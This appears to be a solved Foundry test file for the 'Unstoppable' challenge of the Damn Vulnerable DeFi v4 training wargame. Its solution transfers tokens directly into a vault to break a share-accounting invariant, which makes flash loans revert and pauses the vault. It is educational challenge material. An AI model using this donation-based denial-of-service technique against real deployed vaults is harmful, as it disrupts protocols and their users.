// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "damn-vulnerable-defi-contracts/DamnValuableToken.sol";
import {UnstoppableVault, Owned} from "../src/UnstoppableVault.sol";
import {UnstoppableMonitor} from "../src/UnstoppableMonitor.sol";

contract UnstoppableChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");

    uint256 constant TOKENS_IN_VAULT = 1_000_000e18;
    uint256 constant INITIAL_PLAYER_TOKEN_BALANCE = 10e18;

    DamnValuableToken public token;
    UnstoppableVault public vault;
    UnstoppableMonitor public monitorContract;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);
        // Deploy token and vault
        token = new DamnValuableToken();
        vault = new UnstoppableVault({_token: token, _owner: deployer, _feeRecipient: deployer});

        // Deposit tokens to vault
        token.approve(address(vault), TOKENS_IN_VAULT);
        vault.deposit(TOKENS_IN_VAULT, address(deployer));

        // Fund player's account with initial token balance
        token.transfer(player, INITIAL_PLAYER_TOKEN_BALANCE);

        // Deploy monitor contract and grant it vault's ownership
        monitorContract = new UnstoppableMonitor(address(vault));
        vault.transferOwnership(address(monitorContract));

        // Monitor checks it's possible to take a flash loan
        vm.expectEmit();
        emit UnstoppableMonitor.FlashLoanStatus(true);
        monitorContract.checkFlashLoan(100e18);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public {
        // Check initial token balances
        assertEq(token.balanceOf(address(vault)), TOKENS_IN_VAULT);
        assertEq(token.balanceOf(player), INITIAL_PLAYER_TOKEN_BALANCE);

        // Monitor is owned
        assertEq(monitorContract.owner(), deployer);

        // Check vault properties
        assertEq(address(vault.asset()), address(token));
        assertEq(vault.totalAssets(), TOKENS_IN_VAULT);
        assertEq(vault.totalSupply(), TOKENS_IN_VAULT);
        assertEq(vault.maxFlashLoan(address(token)), TOKENS_IN_VAULT);
        assertEq(vault.flashFee(address(token), TOKENS_IN_VAULT - 1), 0);
        assertEq(vault.flashFee(address(token), TOKENS_IN_VAULT), 50000e18);

        // Vault is owned by monitor contract
        assertEq(vault.owner(), address(monitorContract));

        // Vault is not paused
        assertFalse(vault.paused());

        // Cannot pause the vault
        vm.expectRevert("UNAUTHORIZED");
        vault.setPause(true);

        // Cannot call monitor contract
        vm.expectRevert("UNAUTHORIZED");
        monitorContract.checkFlashLoan(100e18);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */

    /// @dev Exploit: desync between the vault's DVT balance and its issued
    ///      shares (tDVT) — a direct DVT transfer raises totalAssets() without
    ///      touching totalSupply(). Subsequent flashLoan() calls revert with
    ///      InvalidBalance() regardless of the caller, and UnstoppableMonitor
    ///      reacts by pausing the vault (the win condition).
    ///      Root cause: 1-unstoppable/README.md → "Root cause".
    function test_unstoppable() public checkSolvedByPlayer {
        // === Phase 1: sanity ===
        // vault starts at 1:1 ratio, so totalAssets == totalSupply
        // before the attack — otherwise there is nothing to break
        console.log("totalAssetsBefore:", vault.totalAssets());
        console.log("totalSupplyBefore:", vault.totalSupply());
        assertEq(vault.totalAssets(), vault.totalSupply(), "vault not in expected initial state");
        assertEq(token.balanceOf(player), INITIAL_PLAYER_TOKEN_BALANCE, "player must hold 10 DVT");

        // === Phase 2: attack ===
        // A direct transfer bypasses deposit(): totalAssets() reads the DVT
        // balance held by the vault, while totalSupply() reflects the issued
        // shares (tDVT). The transfer raises the former without touching
        // the latter.
        token.transfer(address(vault), token.balanceOf(player));

        // === Phase 3: assertion ===
        // The 1:1 ratio is broken — flashLoan() will now revert with
        // InvalidBalance(), the monitor will pause the vault, and the
        // challenge succeeds.
        console.log("totalAssetsAfter:", vault.totalAssets());
        console.log("totalSupplyAfter:", vault.totalSupply());
        assertNotEq(vault.totalAssets(), vault.totalSupply(), "invariant still holds - attack failed");
        assertEq(vault.totalSupply(), TOKENS_IN_VAULT, "totalSupply must not change: no shares are minted");
        assertEq(vault.totalAssets(), TOKENS_IN_VAULT + INITIAL_PLAYER_TOKEN_BALANCE, "totalAssets must grow by the donated amount");
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private {
        // Flashloan check must fail
        vm.prank(deployer);
        vm.expectEmit();
        emit UnstoppableMonitor.FlashLoanStatus(false);
        monitorContract.checkFlashLoan(100e18);

        // And now the monitor paused the vault and transferred ownership to deployer
        assertTrue(vault.paused(), "Vault is not paused");
        assertEq(vault.owner(), deployer, "Vault did not change owner");
    }
}
